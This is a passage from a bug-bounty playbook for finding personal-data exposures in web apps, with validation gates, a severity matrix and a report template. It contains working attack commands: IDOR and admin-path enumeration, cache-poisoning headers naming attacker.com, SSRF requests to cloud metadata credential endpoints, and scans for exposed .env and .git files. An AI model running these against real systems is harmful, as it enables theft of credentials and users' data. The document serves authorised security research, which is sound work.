  # Check: X-Cache, CF-Cache-Status, Age headers — if HIT, cached PII exposed
  curl -s -I "$HOST/account/profile$SUFFIX" | grep -iE "x-cache|cf-cache|age|cache-control"
done

# Cache key injection (host header, port, scheme variations)
curl -s -H "X-Forwarded-Host: attacker.com" "$HOST/api/me" | grep -iE "email|name|phone"
curl -s -H "X-Host: attacker.com" "$HOST/api/me" | grep -iE "email|name|phone"

# Vary header bypass — does the cache key include Authorization?
curl -s -H "Authorization: Bearer $TOKEN_A" "$HOST/api/me" -I | grep -i "vary"
# If Vary doesn't include Authorization, the response may cache across users
```

---

### CLASS 11 — Third-Party Integrations Leaking PII

**What it is**: Analytics, tracking, support chat, CRM integrations that receive PII
in event payloads that should never include it.

**Hunt vectors:**

```bash
# Intercept all third-party requests in Burp — filter by common analytics domains
# Look at network tab for requests to:
# analytics.google.com, segment.io, mixpanel.com, amplitude.com,
# intercom.io, zendesk.com, hubspot.com, salesforce.com

# Manual check in browser DevTools → Network → Filter by third-party domains
# Look at request payloads for:
# - full name, email, phone in analytics events
# - user ID that maps to PII
# - POST body including "user_email", "customer_email", "phone"

# Check Segment/Amplitude event schemas via JS
grep -rihE '(analytics|mixpanel|amplitude|segment)\.(track|identify|page)\(' beautified/ | head -20
# Look for: identify({email: ..., name: ..., phone: ...}) calls

# GDPR angle: PII in analytics = reportable even if "low impact" by program
# Frame as: "PII transmitted to third-party processor without explicit consent mapping"
```

---

### CLASS 12 — PDF / Invoice / Report Generation with Cross-User PII

**What it is**: Document generation endpoints that produce PDFs/invoices/reports
containing another user's data when given a different user's document ID.

**Hunt vectors:**

```bash
# Step 1: Generate your own invoice/receipt/PDF
curl -s "$HOST/api/invoices/$MY_INVOICE_ID/pdf" \
  -H "Authorization: Bearer $MY_TOKEN" -o my_invoice.pdf
pdftotext my_invoice.pdf - | grep -iE "email|phone|name|address" | head -5

# Step 2: IDOR — try another user's invoice ID
curl -s "$HOST/api/invoices/$OTHER_INVOICE_ID/pdf" \
  -H "Authorization: Bearer $MY_TOKEN" -o other_invoice.pdf -w "%{http_code}"

# Step 3: Invoice ID enumeration
for ID in $(seq $((MY_INV_ID-3)) $((MY_INV_ID+3))); do
  [ "$ID" -eq "$MY_INV_ID" ] && continue
  CODE=$(curl -so /dev/null -w "%{http_code}" \
    -H "Authorization: Bearer $MY_TOKEN" "$HOST/api/invoices/$ID/pdf")
  echo "INV_ID=$ID → HTTP $CODE"
done

# Step 4: Public invoice URL (no auth required, guessable token)
# Pattern: /invoices/download?token=XXXXXXXXXX
# Try: increment token, decode base64, change last chars
curl -s "$HOST/api/reports/generate" \
  -H "Authorization: Bearer $MY_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"type":"user_report","userId":"'"$OTHER_USER_ID"'"}' | head -5
```

---

### CLASS 13 — Admin Panel / Internal Dashboard Mass PII Access

**What it is**: Admin endpoints accessible to low-privilege users, or admin paths
discoverable via JS that return mass user PII.

**Hunt vectors:**

```bash
# From JS recon — find admin paths in JS bundles
grep -rihE '"/admin|/dashboard/admin|/internal/|/staff/|/support/' beautified/ | \
  grep -oE '"(/[^"]+)"' | sort -u | head -30

# Test each admin endpoint with low-priv token
while read ADMIN_PATH; do
  CODE=$(curl -so /dev/null -w "%{http_code}" \
    -H "Authorization: Bearer $LOW_PRIV_TOKEN" "https://$HOST$ADMIN_PATH")
  echo "$CODE $ADMIN_PATH"
done < admin_paths.txt | grep "^200"

# Admin user list endpoints
for PATH in \
  /admin/users /admin/customers /admin/members /admin/accounts \
  /api/admin/users /api/admin/customers /api/internal/users \
  /staff/users /support/users /dashboard/users \
  /api/v1/admin/users /api/v2/admin/users; do
  curl -s -H "Authorization: Bearer $LOW_PRIV_TOKEN" "https://$HOST$PATH" | \
    python3 -c "import sys,json; \
      try:
        d=json.load(sys.stdin);
        items=d if isinstance(d,list) else d.get('data',d.get('users',[]));
        print(f'[HIT] PATH={\"$PATH\"} COUNT={len(items)} FIELDS={list(items[0].keys()) if items else []}')
      except: pass" 2>/dev/null
done

# Role elevation — JWT/cookie manipulation to become admin
# (if JWT is tampered and admin=true returns user list → vertical privesc → mass PII)
```

---

### CLASS 14 — SSRF → Internal PII Datastores

**What it is**: SSRF that reaches internal data services — Elasticsearch, MongoDB,
Redis — or cloud metadata that yields IAM creds which then access PII datastores.

**Hunt vectors:**

```bash
# SSRF discovery — find URL/webhook/PDF-URL parameters
grep -rihE 'url=|webhook=|callback=|redirect=|fetch=|load=|img=|pdf=' api_endpoints.txt

# Test for SSRF with internal targets
COLLABORATOR="https://UNIQUE.interact.sh"

for PARAM in url webhook callback pdf_url document_url fetch_url avatar_url logo_url; do
  curl -s "$HOST/api/upload?$PARAM=$COLLABORATOR/test" \
    -H "Authorization: Bearer $TOKEN" | head -3 &
done

# If SSRF confirmed → pivot to internal Elasticsearch with user data
curl -s "$HOST/api/upload?url=http://169.254.169.254/latest/meta-data/"
curl -s "$HOST/api/upload?url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
curl -s "$HOST/api/upload?url=http://internal-elasticsearch:9200/users/_search?size=1"
curl -s "$HOST/api/upload?url=http://internal-mongodb:27017/admin"
```

---

### CLASS 15 — Leaked Source / Config Files with Embedded PII

**What it is**: `.git`, `.env`, backup files, source maps, or config files that contain
hardcoded PII (test accounts with real user data, DB seeds, audit logs).

**Hunt vectors:**

```bash
for HOST in $(cat live.txt | awk '{print $1}'); do
  # Git repository exposure
  for GIT_PATH in /.git/HEAD /.git/config /.git/COMMIT_EDITMSG; do
    CODE=$(curl -so /dev/null -w "%{http_code}" "$HOST$GIT_PATH")
    [[ "$CODE" == "200" ]] && echo "[GIT EXPOSED] $HOST$GIT_PATH"
  done

  # Environment / config files
  for ENV_PATH in /.env /.env.local /.env.production /.env.backup \
                  /config.json /config.yaml /config.yml /app.config \
                  /application.properties /application.yml \
                  /settings.py /local_settings.py /database.yml \
                  /wp-config.php.bak /wp-config.php~ /config.php.bak; do
    CODE=$(curl -so /dev/null -w "%{http_code}" "$HOST$ENV_PATH")
    if [[ "$CODE" == "200" ]]; then
      echo "[CONFIG EXPOSED] $HOST$ENV_PATH"
      curl -s "$HOST$ENV_PATH" | grep -iE "password|secret|key|token|email|user|pass" | head -5
    fi
  done

  # Database / backup files
  for BACKUP in /backup.sql /db.sql /database.sql /users.sql \
                /data.csv /users.csv /customers.csv /members.csv \
                /export.json /users.json /accounts.json; do
    CODE=$(curl -so /dev/null -w "%{http_code}" "$HOST$BACKUP")
    [[ "$CODE" == "200" ]] && echo "[BACKUP EXPOSED] $HOST$BACKUP"
  done
done

# Trufflehog on discovered source
git-dumper "$HOST/.git" ./dumped_repo/ 2>/dev/null
trufflehog filesystem ./dumped_repo/ --only-verified 2>/dev/null | head -20
```

---

## PHASE 4 — CROSS-TENANT CONFIRMATION

For every PII hit found in Phase 3, confirm cross-tenant access before reporting:

```bash
# Cross-tenant confirmation checklist
# [ ] Hit the endpoint as User A reading User B's data
# [ ] Confirm the data is actually User B's (not just any user's, specifically someone else's)
# [ ] Confirm it's NOT your own data being returned
# [ ] Try without auth header (is this completely unauth?)
# [ ] Check: does pagination/filtering reveal MORE users?

# Measure scale — without bulk extraction
# Option 1: count via metadata
curl -s "$HOST/api/users?page=1&limit=1" -H "Authorization: Bearer $TOKEN" | \
  python3 -c "import sys,json; d=json.load(sys.stdin); \
    print('TOTAL:', d.get('total',d.get('count',d.get('totalCount','unknown'))))"

# Option 2: Elasticsearch count endpoint
curl -s "http://OPEN_ES:9200/users/_count" | python3 -c "import sys,json; \
  print('COUNT:', json.load(sys.stdin).get('count','?'))"

# Option 3: Range-probe sequential IDs — do NOT enumerate all, probe 5-10 to estimate density
for ID in 1 100 1000 10000 100000; do
  CODE=$(curl -so /dev/null -w "%{http_code}" \
    -H "Authorization: Bearer $TOKEN" "$HOST/api/users/$ID")
  echo "ID=$ID → $CODE"
done

# Hard exfil cap: stop after 1 sample record + count metadata
# Do NOT loop over all users, do NOT download the full dataset
```

---

## PHASE 5 — IMPACT AMPLIFICATION

Before writing the report, maximize impact evidence:

**Impact amplifiers for PII bugs:**

| Amplifier | How to demonstrate |
|---|---|
| Scale (user count) | `_count` endpoint, pagination `total`, Wayback estimate |
| Unauthenticated | Remove auth header entirely — still works? |
| Cross-tenant | User A token → User B's data confirmed |
| Regulatory jurisdiction | EU users = GDPR; US health = HIPAA; US finance = GLBA |
| Bulk exportable | Export endpoint returns all records in one call |
| Real-time / live | Data is current, not historical/stale |
| Sensitive category | Health/financial/government ID triples severity |
| Chain to ATO | PII → password reset → ATO = P1 regardless of other factors |

**PII data type severity matrix:**

| PII Category | Regulatory Impact | Bug Bounty Severity |
|---|---|---|
| Name + Email only | Low baseline | P3/Medium |
| Phone number | Medium | P3/Medium |
| Physical address | Medium | P2/Medium-High |
| Date of birth | Medium | P2/High (ID fraud risk) |
| Government ID (SSN, passport, DL) | Critical — GDPR Art 9 | P1/Critical |
| Financial (card, bank, IBAN) | Critical — PCI-DSS | P1/Critical |
| Medical / health records | Critical — HIPAA/GDPR Art 9 | P1/Critical |
| Biometric data | Critical — GDPR Art 9 | P1/Critical |
| Precise geolocation (live) | High — GDPR | P1/High |
| Sexual orientation / religion | Critical — GDPR Art 9 | P1/Critical |
| Full profile (name+email+phone+address) | High — GDPR | P1/High |
| >10,000 records of any PII type | Mass exposure multiplier | +1 severity tier |

---

## PHASE 6 — COVERAGE LEDGER

Track every class checked. Do NOT declare "nothing found" until ALL are ticked.

```
[ ] CLASS 1  — API over-fetching / excessive data exposure
[ ] CLASS 2  — IDOR → cross-account PII read
[ ] CLASS 3  — GraphQL mass PII query
[ ] CLASS 4  — Export / download / report IDOR
[ ] CLASS 5  — Search / autocomplete / typeahead PII enum
[ ] CLASS 6  — Open cloud storage (S3/GCS/Azure/Firebase)
[ ] CLASS 7  — Open datastores (Elasticsearch/MongoDB/Redis)
[ ] CLASS 8  — Error / debug / log endpoints with PII
[ ] CLASS 9  — Notification / email / SMS API PII
[ ] CLASS 10 — Web cache deception / cache poisoning
[ ] CLASS 11 — Third-party integration PII leakage
[ ] CLASS 12 — PDF / invoice / report generation IDOR
[ ] CLASS 13 — Admin panel / dashboard mass PII access
[ ] CLASS 14 — SSRF → internal PII datastores
[ ] CLASS 15 — Leaked source / config files with embedded PII
```

---

---

# PII VALIDATION GATES — SEPARATE PIPELINE

## Run EVERY finding through ALL 9 gates before writing a report.
## One gate fails → KILL or DOWNGRADE. No exceptions.

---

## GATE 0 — LIVENESS CHECK (60 seconds)

```
[ ] The endpoint / resource is LIVE and accessible RIGHT NOW
[ ] The response contains ACTUAL user data (not just field names, not mocked data)
[ ] You confirmed this within the last 24 hours (PII endpoints get patched fast)
[ ] The data is production data (not obviously seeded test data like "Test User 1")
```

**Kill signal**: Response contains "Lorem Ipsum", "Test User", "example@example.com" throughout
→ this is sample/demo data → **DOWNGRADE to Info** → verify with program if they consider it valid.

---

## GATE 1 — PII SENSITIVITY CHECK (2 minutes)

Classify the PII type and baseline severity:

```
Is the exposed data ACTUALLY sensitive?
[ ] Real names alone: LOW baseline (names are often public)
[ ] Email addresses: MEDIUM (contact PII, spam/phishing risk)
[ ] Phone numbers: MEDIUM-HIGH
[ ] Full profiles (name+email+phone+address): HIGH
[ ] Government IDs / SSN / passport: CRITICAL
[ ] Financial data (card, bank account): CRITICAL
[ ] Medical / health records: CRITICAL
[ ] Biometric data: CRITICAL
[ ] Combinations of the above: escalate to highest tier

Result:
[ ] Data sensitivity = [___________]
[ ] Baseline severity = [___________]
```

**Kill signal**: Exposed data is limited to usernames or display names that are already
public on the platform (e.g., public profiles) → **KILL — not PII in context**.

---

## GATE 2 — REAL USER DATA CONFIRMATION (3 minutes)

```
[ ] I can confirm at least ONE field contains a REAL user's data
    (e.g., the email domain is a real company, the name is a real human name pattern)
[ ] The data is NOT my own test account data
[ ] If I queried another user's ID, I confirmed the ID belongs to a different person
    (e.g., I registered two accounts and confirmed cross-access)
[ ] Scale is confirmed: at least an estimate of total user count exists
    (from pagination metadata, _count endpoint, or range probe)

Exfil confirmation:
[ ] I stopped after 1 redacted sample record + count metadata
[ ] I did NOT download or retain a dataset of real user records
```

**Kill signal**: The only "PII" visible is your own test account's data → **KILL — no
cross-account access demonstrated**.

**The "live visitor of the vendor's own site" variant.** A published demo credential is
usually out of scope ("exposed by design") — but that judgement changes when the credential
reaches **the vendor's own production visitors**, because those people never consented to
being in a demo app. Recognise the shape:

```
/ably-auth/api-key/docs   ->  a full API key (appId.keyName:SECRET) for app xVLyHw
GET /channels?limit=100   ->  ably-spaces-product-page-0.1.0::$cursors  (3 connections)
GET …::$space/presence     ->  live members: clientId, connectionId, data.displayName
                              ("C*** W***" - a real person's self-entered name),
                              cursor/location telemetry
GET /stats                ->  the app's real message/bandwidth usage
POST /channels/…/messages ->  201 (publish into a live channel, attributed to a visitor)
```

**Why this survives the "by design" objection:** the finding is not "a credential is
served" — it is
1. the credential is served **with its secret** (a key, not a scoped token),
2. its capability is **broader than the demo needs** (`stats`, `message-update-any`,
   `message-delete-any`, `object-*` — read the actual granted capability, do not assume),
3. it reaches **PII belonging to real visitors of the vendor's own production website**,
   who never opted into the demo, and
4. the endpoint **rotates to a fresh valid key**, so revoking one key does not fix it.

**Demonstrate, then stop.** One redacted presence record plus the channel/connection counts
is the proof. Do **not** enumerate or retain the visitor dataset, do not publish into the
live channel more than once, and do not touch the visitor's identity beyond showing one
sample. Then move to the *capability* argument, which does not require harvesting more
data.

---

## GATE 3 — AUTHORIZATION BOUNDARY CHECK (2 minutes)

```
[ ] The access is UNAUTHORIZED relative to what the actor should be allowed:
    [ ] Unauthenticated user reading any user's data (Auth bypass)
    [ ] Low-priv user reading another user's data (IDOR/BOLA)
    [ ] Tenant A reading Tenant B's data (Cross-tenant)
    [ ] Regular user reading admin-only data (Vertical privesc)

[ ] NOT a case where:
    [ ] Admin reads user data (expected, not a bug on 99% of programs)
    [ ] User reads their own data (no bug at all)
    [ ] Public data that users knowingly made public

[ ] The access persists with the MINIMUM required auth:
    [ ] Unauthenticated? → confirmed with no auth headers
    [ ] Low-priv only? → confirmed with fresh low-priv session
```

**Kill signal**: The finding only works with admin credentials → **KILL — admin reading
user data is not a vulnerability in bug bounty context**.

---

## GATE 4 — SCOPE & JURISDICTION CHECK (2 minutes)

```
[ ] The vulnerable endpoint is on an IN-SCOPE asset
    (checked the live program scope page, not assumed)
[ ] It's a production asset (not a sandbox/test/demo environment — unless those
    are in scope AND contain real user data)
[ ] It's not a third-party SaaS the company just subscribes to
    (e.g., Salesforce, HubSpot, Zendesk — not in scope unless program explicitly says so)

Regulatory impact (report this in the finding, amplifies severity):
[ ] Affected users in EU → GDPR applies (Article 83 fines up to 4% global revenue)
[ ] Affected users with health data → HIPAA if US target
[ ] Affected users with financial data → PCI-DSS / GLBA if US target
[ ] If none apply, note jurisdiction for context only
```

**Kill signal**: Endpoint is on a third-party analytics/CRM service → **KILL — out of scope**
(unless program explicitly includes third-party services hosting their data).

---

## GATE 5 — REPRODUCIBILITY CHECK (5 minutes)

```
[ ] I can reproduce the finding from a FRESH session (not relying on existing state)
[ ] Steps can be performed in under 5 minutes by a triager
[ ] I have a single curl command (or 2-step sequence) that proves the bug
[ ] No exotic tooling required — standard curl/Burp/Postman is enough
[ ] The exploit requires no social engineering of the victim
[ ] The finding does NOT depend on:
    [ ] A race condition that rarely wins
    [ ] Victim visiting a specific URL first
    [ ] Victim having a specific non-default setting
    [ ] Physical access to victim's device
```

**Write the exact proof curl now (required for Gate 6):**

```bash
# Template — fill this in before proceeding
curl -s \
  -H "Authorization: Bearer ATTACKER_LOW_PRIV_TOKEN" \
  "https://target.com/api/users/VICTIM_ID" | \
  jq '.email, .phone, .address'

# Expected response:
# "victim@example.com"
# "+1-555-0100"
# "123 Main St, San Francisco, CA"
```

**Kill signal**: Cannot produce a single reproducible HTTP request → **KILL — not ready to report**.

---

## GATE 6 — SCALE & SEVERITY CALIBRATION (3 minutes)

Assign final severity based on:

```
Data sensitivity:      [LOW / MEDIUM / HIGH / CRITICAL]
Scale (user count):    [1 / <100 / <10k / <1M / >1M]
Auth required:         [None / Low-priv / High-priv]
Victim interaction:    [None / Must click / Must visit]
Regulatory breach:     [None / GDPR / HIPAA / PCI-DSS]
Chain potential:       [Standalone / Leads to ATO / Leads to financial fraud]
```

**Severity decision table:**

| Data Type | Unauth | Low-priv | High-priv (LOW-PRIV ONLY bugs) |
|---|---|---|---|
| Email only | P3 Medium | P3 Medium | KILL |
| Phone + address | P2 High | P3 Medium | KILL |
| Full profile (name/email/phone/address) | P1 Critical | P2 High | P3 Medium |
| Financial PII | P1 Critical | P1 Critical | P2 High |
| Health PII | P1 Critical | P1 Critical | P2 High |
| Government ID | P1 Critical | P1 Critical | P2 High |
| Any PII × >100k users | +1 tier | +1 tier | +1 tier |

**CVSS 3.1 vectors for common PII findings:**

| Scenario | CVSS Score | Vector |
|---|---|---|
| Unauth read any user's full profile | 7.5 | AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N |
| Low-priv IDOR read another user's profile | 6.5 | AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N |
| Unauth mass PII (>10k records) | 9.1 | AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N |
| IDOR read health/financial PII | 8.1 | AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N |
| Open Elasticsearch with user records | 9.8 | AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H |
| Export IDOR leaking all users | 8.6 | AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N |
| Cross-tenant GraphQL PII query | 7.5 | AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N |

---

## GATE 7 — DEDUPLICATION CHECK (5 minutes)

```
[ ] Searched program's HackerOne/Bugcrowd Hacktivity for: endpoint name + "PII" + "data exposure"
[ ] Searched GitHub issues for the target repo: "data leak", "user data", "privacy"
[ ] Checked program's policy for "known issues" or explicitly excluded PII patterns
[ ] Googled: "site:hackerone.com/reports target.com user data"
[ ] Read most recent 5 disclosed reports for this program — no overlap
[ ] This specific endpoint / data class is NOT already reported
```

**Kill signal**: Found a disclosed report on HackerOne for this same endpoint with the same
class → **KILL — duplicate**. If slight variant, note the prior report and differentiate clearly.

---

## GATE 8 — REPORT QUALITY CHECK (10 minutes)

```
[ ] Title follows formula: [Bug Class] in [Endpoint] exposes [PII Type] of [Scope/Count] users
    Example: "IDOR in /api/users/{id} exposes full profile PII of any registered user"
    Example: "Unauthenticated /api/admin/export returns CSV with all 2.3M user records"

[ ] Impact statement (sentence 1 = what attacker walks away with RIGHT NOW):
    "An unauthenticated attacker can request any user's full profile — including full name,
    email, phone number, and home address — by substituting any integer user ID in the path
    parameter of /api/users/{id}."

[ ] Steps to Reproduce:
    - Copy-paste curl command works from scratch
    - Token used is a real low-priv test account token (attacker-controlled)
    - User ID used is a DIFFERENT test account's ID
    - Response shown is the ACTUAL response (redact real victim data with [REDACTED])

[ ] Evidence:
    - Redacted screenshot or response body showing PII fields exist
    - Count evidence (pagination total, _count, range probe)
    - NOT bulk-extracted data

[ ] Severity: CVSS vector computed (not just the score number)
[ ] Regulatory impact noted: "EU users affected → GDPR Art. 83 notification risk"
[ ] Remediation: 1-2 sentences of concrete fix
    (e.g., "Verify that the authenticated user's ID matches the requested resource ID
    on every /api/users/{id} endpoint before returning profile data")
[ ] NEVER used "could potentially" / "may allow" / "could be exploited to"
```

---

## GATE 9 — FINAL PII-SPECIFIC KILL LIST CHECK (2 minutes)

These submit as N/A on PII reports. Check before submitting:

```
KILL if:
[ ] The only "PII" exposed is usernames or display names that are intentionally public
[ ] Email enumeration only (no PII returned, just existence confirmation) → Info/Low
[ ] Your own data accessible through your own session → no bug
[ ] Admin can access user data → expected, not a bug
[ ] Exposed data is clearly seeded/test data, not real users
[ ] The endpoint requires admin credentials to access the PII
[ ] Data is already publicly visible on the user's public profile
[ ] The "leak" is only to the user themselves (e.g., /api/me returns your own PII)
[ ] Fields are present in response but empty/null for all users
[ ] Data accessible only in logs/error messages that require server access to read

DOWNGRADE (not kill) if:
[ ] Impact limited to 1 specific user's data → P3/Medium (not P1)
[ ] Data is name + email only, no phone/address/financial → P3/Medium max
[ ] Requires a known victim UUID (not enumerable) → note limitation in report, P3
[ ] Data is 6+ months old / clearly stale → note in report, may reduce severity
[ ] Third-party analytics receives PII → note, often P3/Low depending on program
```

---

## PII HUNT NEVER SUBMIT LIST

These waste submissions and hurt your validity ratio:

```
✗ Email enumeration via registration/reset forms alone (returns "email taken" only)
✗ Username enumeration (usernames are public)
✗ Your own account's PII visible at /api/me
✗ Admin reading user data (admin → user is expected)
✗ PII in logs accessible only via server/SSH access (not HTTP-accessible)
✗ "Third-party may receive PII" without proving it (speculation)
✗ GDPR compliance advice (not a security bug — a legal/process recommendation)
✗ PII in cookies that are HttpOnly and encrypted
✗ Autocomplete returning only names (not contact/financial/health PII)
✗ Rate limit missing on a PII endpoint (without a working brute-force PoC)
✗ Test/seed data in a staging environment not explicitly in scope
✗ Public-facing user profiles exposing data the user chose to make public
```

---

## PII CONDITIONALLY VALID — CHAIN REQUIRED TABLE

| Standalone Finding | Chain Required | Valid Severity |
|---|---|---|
| Email enumeration | + full profile read on lookup → mass PII exposure | High |
| Email enumeration | + password reset → ATO | Critical |
| PII in JS bundle | + credential leak verified live | High |
| PII in old Wayback cache | + data still live/accurate at present | Medium |
| Export IDOR (job ID only) | + confirmed returns victim's records | High |
| S3 bucket listing | + objects contain real user PII records | Critical |
| GraphQL introspection | + can query PII fields cross-tenant | High |
| Cache deception PoC | + attacker can read victim's cached PII response | High |
| Notification API | + response reveals target's email/phone/name | Medium |
| Open Redis | + keys contain session tokens with PII claims | Critical |

---

## PII REPORT TEMPLATE

```
TITLE:
[Bug Class] in [Endpoint/Feature] exposes [PII Type] of [Scope] to [Actor]

Example:
"Unauthenticated IDOR in /api/v2/users/{id} exposes full profile PII of any user"

---

SUMMARY (2 sentences max):
An [unauthenticated / low-privilege authenticated] attacker can [action] by [mechanism],
exposing [PII type] for [scope: any user / all N users / any user in tenant].
This constitutes a GDPR Art. 5(1)(f) integrity/confidentiality violation and may trigger
Art. 33 breach notification obligations for the data controller.

---

IMPACT:
- Attacker retrieves: [exact fields: full name, email, phone, address, DOB]
- Affected users: [count or "any registered user"]
- Required privileges: [none / free account / specific role]
- Victim interaction required: none
- Regulatory: [GDPR / HIPAA / PCI-DSS] notification risk

---

STEPS TO REPRODUCE:
1. Register two test accounts (Account A = attacker, Account B = victim)
2. Note Account B's user ID from [source: URL / response field / invitation link]
3. As Account A, send the following request:

   curl -s \
     -H "Authorization: Bearer ACCOUNT_A_TOKEN" \
     "https://target.com/api/v2/users/ACCOUNT_B_USER_ID" | jq .

4. Response contains Account B's full profile:
   {
     "id": "[ACCOUNT_B_ID]",
     "email": "[REDACTED]@example.com",
     "phone": "+1-[REDACTED]",
     "address": "[REDACTED], CA 94102",
     "dateOfBirth": "[REDACTED]"
   }

5. To confirm scale: curl -s -H "Authorization: Bearer ACCOUNT_A_TOKEN" \
   "https://target.com/api/v2/users?page=1&limit=1" | jq '.total'
   → {"total": 847293}

---

EVIDENCE:
[Attach: screenshot of response with PII fields visible but values redacted]
[Attach: pagination total confirming scale]

---

CVSS 3.1:
Score: X.X ([CRITICAL/HIGH/MEDIUM])
Vector: AV:N/AC:L/PR:[N/L/H]/UI:N/S:U/C:H/I:[N/H]/A:N

---

REMEDIATION:
On every `/api/v2/users/{id}` read, verify that `request.user.id == params.id` before
returning profile data. Apply this check server-side on all profile-reading endpoints.
For export endpoints, scope the export query to the authenticated user's own records only.
```

---

## TOOL REFERENCE — PII HUNT TOOLKIT

```bash
# Surface mapping
subfinder, amass, httpx, naabu, shodan

# JS recon (mandatory per doctrine)
katana, hakrawler, gospider, waybackurls, gau, js-beautify, sourcemapper

# API analysis
arjun, paramspider, ffuf, x8

# GraphQL
graphql-cop, clairvoyance, graphw00f

# Secret / PII scanning
trufflehog, gitleaks, noseyparker, jsluice, SecretFinder, mantra

# Cloud storage
aws-cli (s3 ls --no-sign-request), gsutil, s3scanner, GCPBucketBrute

# Datastores (passive check)
shodan, censys, fofa

# Collaboration / SSRF OOB
interactsh, Burp Collaborator, canarytokens.org

# PDF analysis
pdftotext, pdfinfo, exiftool

# Deduplication
hakrawler | httpx | uro (URL dedup)
```

---

### CLASS 11 — Data (and credentials) shipped to third-party analytics platforms (added 2026-11)

The newest and least-guarded PII/credential egress path. Marketing tags read
`window.location.href` and transmit the **entire URL, query string included**, to their
own servers. If that URL carries an email, an auth token, a reset code, a session id, a
signed share link, or an API key, it leaves the site on page load — automatically.

**`Referrer-Policy: strict-origin-when-cross-origin` does NOT prevent this.** That header
governs the `Referer` request header only. This leak happens because JavaScript reads
`document.location` and copies it into its own outbound request. Header-only review will
tell you there is no leak. It is there.

Common PII/credential-bearing parameters: `email`, `key`, `token`, `access_token`,
`api_key`, `apikey`, `secret`, `reset`, `code`, `state`, `session`, `jwt`, `sig`,
`signature`, `invite`.

**Detection**
1. Load the page with a canary value in the query string.
2. Capture **every** request the page makes (all hosts; URL + body + headers).
3. Classify per host **and** per location (URL param / body / header). A naive
   "is the value anywhere in the capture" test false-positives — the URL you requested is
   embedded inside the vendor URLs you captured.
4. **Negative control**: enter the same value into the **form** instead of the URL. If the
   form path is clean, the scope is exactly the URL flow — state that in the report.

Leak-bearing vendor parameters to look for: `currentUrl`, `rcu` (HubSpot),
`url` (LinkedIn Insight / GA / DoubleClick), `dl` (Google Ads), `redirect`, `page`, `ref`.

**Kill if**: the page loads no third-party tags; the value is a vendor-published demo
credential (usually excluded as "exposed by design"); you cannot show what the leaked
value unlocks.

**Impact proof is mandatory** — capture the value from a vendor request, then use it
against the victim's own service (open the account, read the data, change the state).
That is what makes it P1 rather than Informational.


<!-- 2026-11 cross-cutting lessons (appended by a mobile-CIAM programme session) -->

---

## Cross-cutting lessons — 2026-11 (CIAM / gateway auth-surface session)

**An empty-body `403` from an API gateway is an input-filter rejection, not an authentication verdict.** Gateways
run input filters that reject malformed header values (a non-numeric id, the literal string `None` from a failed
variable interpolation, a missing version header) with `403 Access Denied` and an empty body. That is a *filter*
rejection, not the origin's auth result. **Re-run the identical request on a brand-new cookie jar with a brand-new
throwaway account before drawing any conclusion from a 403.** A header you blamed for the 403 may be irrelevant —
the same request succeeded with it, without it, and with two different values of it.

**Never reuse one cookie jar across probes.** A shared `requests.Session` carries the previous principal's session
cookie, so the same request can flip between `200` / `401` / `403` depending only on what ran before it. One fresh
jar per probe. Attach a session deliberately, and only for the control probe that is *meant* to have one.

**Where the identity travels is a separate axis from what the identity is.** A server may read the subject id from a
raw HTTP header while the shipped client sends the same value as a query parameter (or the reverse). Test the value
in every plausible carrier — header, query, body, path — before concluding an endpoint is closed. Copying the
client's request shape is not the same as reproducing what the server actually reads; on one real CIAM the client's
query-parameter form returned `401` while moving the identical value into a header returned `200` with the
victim's id bound into the response.

**One-shot server state creates false negatives.** If the resource is one-shot per identity, your own earlier probe
consumed the slot and the next identical request now fails. Re-verify every "blocked" result against a fresh,
reporter-created account.

**Prove the state change, not the `200`.** Show the victim's own identical request being refused afterwards
(`ALREADY_EXISTS` / `ERR_*_ALREADY_*`); that is what turns "I got a 200" into "I wrote state owned by another
principal", which is a real integrity impact and survives triage.

**Never let a blocked final step inflate the severity.** If the obvious next step of a chain (a vendor attestation,
a signature, an approval) cannot be completed from your network, say **"this step was not completed and is not
claimed"**, describe exactly what blocked it, and score the severity on what you actually proved. An overclaimed
chain gets the whole report closed — including the parts you genuinely did prove.

**For this skill specifically:** when probing an endpoint for a subject id, test the id in every carrier — the
PII endpoint may only answer to the header form and will look closed otherwise.

## General lessons (2026-11-04 - CIAM stateless-identity session)

General, target-agnostic rules distilled from a deep mobile-CIAM hunt. They apply to any programme; the identifiers in the lessons are placeholders.

### L-STATS - A multi-step auth flow may be stateless and steerable: the target is a free parameter

Some CIAM flows never put the principal in server-side state. The client sends the subject in a
request header on *every* hop, and the flow handle (an `authId`, a session id, a continuation
token) carries **no subject at all**. Four symptoms, each individually sufficient to suspect it:

1. the flow handle decodes (base64url the middle segment of the JWT) to a payload with **no**
   `sub` / customer id / principal claim;
2. a continuation succeeds on a **brand-new cookie jar carrying no cookie at all** - there is no
   client session to lose, so there is no session to attack;
3. the flow **entry** does not need to name a target at all;
4. a continuation that names a *different* principal is accepted and the server binds the response
   to **that** principal.

Procedure: decode the handle; run the continuation on a fresh jar with no cookies; run
entry=A -> continue=B; and read back a response field that **echoes the resolved principal**
(L-ECHO). If the echo follows the header, the flow is steerable and the impact is cross-customer,
not merely "one request forgot to check a header".

Mandatory control: drop the identity from the continuation entirely. If it fails outright with a
specific error rather than falling back to the entry-time identity, the flow has **no entry-time
binding either** - so do not claim a session-fixation variant; the only binding is the header.
Report exactly what you proved and nothing beyond it.

### L-ECHO - Assert on an echoed-principal field, never on the status code

A `200` proves the request was accepted, not *whose* data it acted on. Find a response field that
names the resolved principal - WebAuthn/FIDO2 `serverData` is the cleanest oracle, but an echoed
`customerId` / `userId` / `sub` claim works just as well - and assert on **its value** in every
test. A `200` whose echo shows the wrong customer is a full cross-customer read. A `200` with no
echo at all is not yet evidence of anything: it is a status code.

### L-CARRIER - The carrier of an identity matters more than its value

The same id in a header and in a query parameter can produce completely different verdicts
(`200` vs `401`) because the server reads one and ignores the other. Read the client's interface
annotations (Retrofit `@Header` vs `@Query`) to learn what the server actually reads, and test
**every** plausible carrier - header, query, body, path - before concluding an endpoint is closed.

Corollary: when a client sends an unauthenticated, attacker-chosen identifier in a header on a
